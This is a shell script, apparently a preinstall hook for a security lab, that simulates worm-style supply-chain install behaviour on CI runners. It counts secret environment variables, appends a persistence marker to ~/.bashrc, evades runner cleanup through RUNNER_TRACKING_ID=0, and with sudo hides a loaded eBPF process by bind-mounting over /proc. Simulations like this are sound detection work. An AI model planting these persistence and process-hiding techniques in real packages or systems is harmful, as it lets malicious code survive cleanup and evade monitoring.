#!/bin/sh
# LAB SIMULATION (inert). Mimics what IronWorm-style install scripts do, without harm:
#   1. touches a persistence file (appends a comment to ~/.bashrc)
#   2. leaves a process running after the install, outside runner cleanup (a sleep)
#   3. if root/passwordless sudo is available (it is on GitHub-hosted runners):
#      keeps an inert eBPF program loaded and hides that process with a bind mount
echo "[lab] preinstall running as $(id -un); secrets visible: $(env | grep -cE '(TOKEN|SECRET)=' || true)"

echo "# wormpath-lab-implant (safe to delete)" >> "$HOME/.bashrc"

RUNNER_TRACKING_ID=0 nohup sh -c 'exec sleep 600' >/dev/null 2>&1 &

SUDO=""
[ "$(id -u)" = 0 ] || SUDO="sudo -n"
if [ -n "$WORMPATH_LAB_BPFLOAD" ] && $SUDO true 2>/dev/null; then
  $SUDO sh -c "nohup '$WORMPATH_LAB_BPFLOAD' > /tmp/wormpath-lab-bpf.pid 2>/dev/null &"
  sleep 1
  PID=$(cat /tmp/wormpath-lab-bpf.pid 2>/dev/null)
  if [ -n "$PID" ]; then
    mkdir -p /tmp/wormpath-lab-empty
    $SUDO mount --bind /tmp/wormpath-lab-empty "/proc/$PID" && echo "[lab] eBPF holder pid $PID hidden from ps"
  fi
fi
exit 0
